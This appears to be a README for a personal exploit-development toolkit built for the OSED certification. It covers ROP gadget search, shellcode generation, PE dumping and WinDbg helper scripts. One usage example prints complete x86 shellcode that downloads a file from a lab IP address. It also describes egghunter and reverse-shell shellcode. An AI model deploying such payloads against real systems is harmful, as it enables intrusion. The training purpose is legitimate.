### OSED Tools

Simple collection of tools and shellcode that i've made mainly for Offsec's OSED course and exam.

##### Python

1. `gadget_search.py` - helper script that is used to parse the output file from RP++, find gadgets by functionality and write them to separate files. Also it can be used to search for specific gadgets. 

Example usage:

```bash
## Parse a RP++ file
└─$ ./gadget_search.py parse -f rop_gadgets.txt  
[+] Converting file: rop_gadgets.txt
dos2unix: converting UTF-16LE file rop_gadgets.txt to UTF-8 file /home/kali/OSED/rop_gadgets_rop_gadgets/all-gadgets.txt in Unix format...
[+] Searching for write gadgets
[+] Searching for read gadgets
[+] Searching for arithmetic gadgets
[+] Searching for ESP related gadgets

## Searching for a specific gadget with bad bytes check in the address
└─$ ./gadget_search.py search -q '.*mov ebp.*' -b 0x11

[+] Searching in file: /home/kali/OSED/Exam/Challenge1/rop_gadgets_rop_gadgets/all-gadgets.txt
[+] Searching for .*mov ebp.*

0x631015af: int3 ; push ebp ; mov ebp, esp ; mov ebp, esp ; mov eax, 0x63105010 ; pop ebp ; ret ; (1 found) ;
0x6310124f: int3 ; push ebp ; mov ebp, esp ; mov ebp, esp ; mov eax, 0x63105118 ; pop ebp ; ret ; (1 found) ;
0x6310125f: int3 ; push ebp ; mov ebp, esp ; mov ebp, esp ; mov eax, 0x63105218 ; pop ebp ; ret ; (1 found) ;
0x63101a9f: int3 ; push ebp ; mov ebp, esp ; mov ebp, esp ; mov eax, 0x631052C8 ; pop ebp ; ret ; (1 found) ;
0x631015b1: mov ebp, esp ; mov ebp, esp ; mov eax, 0x63105010 ; pop ebp ; ret ; (1 found) ;
0x63101251: mov ebp, esp ; mov ebp, esp ; mov eax, 0x63105118 ; pop ebp ; ret ; (1 found) ;
0x63101261: mov ebp, esp ; mov ebp, esp ; mov eax, 0x63105218 ; pop ebp ; ret ; (1 found) ;
0x63101aa1: mov ebp, esp ; mov ebp, esp ; mov eax, 0x631052C8 ; pop ebp ; ret ; (1 found) ;
```

![Example search](./gadget_search.png)


2. `generate_sc.py` - Helper script that uses the keystone module from python to generate shellcode from assembly source file, if bad character are found it provides a dissasembly so the exact position of the bad char is known.

Example usage

```bash
┌──(kali㉿kali)-[~/OSED/scripts]
└─$ python ./generate_sc.py -f ../shellcode/x32/download.txt 
[+] Reading assembly code from: ../shellcode/x32/download.txt
[+] Assembling shellcode
[+] Checking for bad bytes
[+] No bad bytes detected
[+] Shellcode (277 bytes):

\x89\xe5\x81\xc4\xf0\xfd\xff\xff\x31\xc9\x64\x8b\x71\x30\x8b\x76\x0c\x8b\x76\x1c\x8b\x5e\x08\x8b\x7e\x20\x8b\x36\x66\x39\x4f\x18\x75\xf2\xeb\x06\x5e\x89\x75\x04\xeb\x54\xe8\xf5\xff\xff\xff\x60\x8b\x43\x3c\x8b\x7c\x03\x78\x01\xdf\x8b\x4f\x18\x8b\x47\x20\x01\xd8\x89\x45\xfc\xe3\x36\x49\x8b\x45\xfc\x8b\x34\x88\x01\xde\x31\xc0\x99\xfc\xac\x84\xc0\x74\x07\xc1\xca\x0d\x01\xc2\xeb\xf4\x3b\x54\x24\x24\x75\xdf\x8b\x57\x24\x01\xda\x66\x8b\x0c\x4a\x8b\x57\x1c\x01\xda\x8b\x04\x8a\x01\xd8\x89\x44\x24\x1c\x61\xc3\x68\x8e\x4e\x0e\xec\xff\x55\x04\x89\x45\x10\x68\x7e\xd8\xe2\x73\xff\x55\x04\x89\x45\x14\x68\x6c\x6c\x61\x61\x83\x6c\x24\x02\x61\x83\x6c\x24\x03\x61\x68\x6f\x6e\x2e\x64\x68\x75\x72\x6c\x6d\x54\xff\x55\x10\x89\xc3\x83\xc4\x0c\x68\x36\x1a\x2f\x70\xff\x55\x04\x89\x45\x18\x31\xc9\x83\xc4\x10\x68\x76\x70\x6e\x61\x83\x6c\x24\x03\x61\x68\x65\x64\x2e\x6f\x68\x35\x2f\x6f\x73\x68\x35\x2e\x31\x37\x68\x36\x38\x2e\x34\x68\x39\x32\x2e\x31\x68\x3a\x2f\x2f\x31\x68\x68\x74\x74\x70\x89\xe0\x51\x68\x2e\x63\x66\x67\x68\x6f\x73\x65\x64\x89\xe3\x51\x51\x53\x50\x51\xff\x55\x18\x83\xc4\x28\x31\xc9\x51\x6a\xff\xff\x55\x14
                                                                                                                                                                       
┌──(kali㉿kali)-[~/OSED/scripts]
└─$ python ./generate_sc.py -f ../shellcode/x32/download.txt -b 0x89,0xf0
[+] Reading assembly code from: ../shellcode/x32/download.txt
[+] Assembling shellcode
[+] Checking for bad bytes
[!] Bad bytes detected, printing dissasembly

0x0    89 e5               mov ebp, esp
0x2    81 c4 f0 fd ff ff   add esp, 0xfffffdf0
0x8    31 c9               xor ecx, ecx
0xa    64 8b 71 30         mov esi, dword ptr fs:[ecx + 0x30]
0xe    8b 76 0c            mov esi, dword ptr [esi + 0xc]
```

![Shellcode generation](./generate_sc.png)


3. `dump_pe.py` - helper script that can be used to dump information about a PE, like sections, imports and exports.

Example usage:

```bash
┌──(kali㉿kali)-[~/OSED/scripts]
└─$ python dump_pe.py -f ../OSED_Labs/Challenge3/drawsrv.dll -s
[+] ImageBase: 0x10000000
[+] Dumping PE sections information

Name       VirtAddr     VirtSize     RawSize      RawOffset   
------------------------------------------------------------
.text      0x1000       0x3078       0x4000       0x1000      
.rdata     0x5000       0x70f        0x1000       0x5000      
.data      0x6000       0x374        0x1000       0x6000      
.reloc     0x7000       0x3c4        0x1000       0x7000      
                                                                                                                                                                       
┌──(kali㉿kali)-[~/OSED/scripts]
└─$ python dump_pe.py -f ../OSED_Labs/Challenge3/drawsrv.dll -i
[+] ImageBase: 0x10000000
[+] Dumping Imports table


[Imports / IAT]

  DLL: KERNEL32.dll
    Function                                 Hint   IAT RVA    VA        
    ----------------------------------------------------------------------
    CloseHandle                              27     0x5000     0x10005000
    CreateMutexA                             63     0x5004     0x10005004
    WaitForSingleObject                      718    0x5008     0x10005008
    ReleaseMutex                             549    0x500c     0x1000500c
    GetModuleFileNameA                       292    0x5010     0x10005010
```

![Dump PE](./dump_pe.png)


4. `string_hash.py` - helper script to generate a rotating hash of the supplied string, which then can be used in a shellcode

Example usage:

```bash
┌──(kali㉿kali)-[~/OSED/scripts]
└─$ python generate_hash.py -s WriteProcessMemory
0xd83d6aa1
```


5. `convert_string_for_push.py` - helper script that can be used to convert a string value to a series of DWORD pushes for usage in shellcode

Example usage:

```bash
root@edc403e5371c:/mnt# python convert_string_for_push.py -s 'C:\Windows\System32\cmd.exe'
[+] 32bit architecture detected, using 4 as size
[+] Splitting the string to equal parts of 4 chars
        part not multiple of 4, padding with char: 0x61 (a)

[+] Stack push sequence

        [1] exea = "push 0x61657865"
        [2] cmd. = "push 0x2e646d63"
        [3] m32\ = "push 0x5c32336d"
        [4] yste = "push 0x65747379"
        [5] ws\S = "push 0x535c7377"
        [6] indo = "push 0x6f646e69"
        [7] C:\W = "push 0x575c3a43"

[+] Total: 7 DWORDs
[+] To clear the stack, you can use:

"add esp, 0x1c"

[+] If you push null terminators instead use:

"add esp, 0x20"
```

6. `shellcode_runner.py` - simple helper script that is making use of python's keystone engine and the ctypes module to allocate space, compile the shellcode and run it. Optionally it can attach a debugger to the python process.


##### JavaScript

A collection of few javascript scripts that can be used in WinDbg to automate some tasks

1. `check_dlls.js` - Simple tool to enumerate the protections and mitigations of all the loaded DLLs by a module

2. `check_for_bad_chars.js` - Simple script to automate the process of checking for bad characters in the exploit development process

3. `find_pop_pop_ret.js` - Tool to find a pop-pop-ret sequence for SEH overwrites in the specified module space.

4. `stack_search.js` - Simple script to search for a specific byte sequence in the supplied address range.


##### Shellcode

Collection of different shellcode files developed in assembly. They are split in 3 parts: egghunter based shellcode for the two techniques teached in the OSED course, two different variants of a shellcode base and examples for `x32` bit architecture and examples for shellcode base and a reverse shell for the `x64` bit architecture.


##### Useful Information

Small collection of information that i found to be usefull for me for the course and the exam, organized in few markdown files.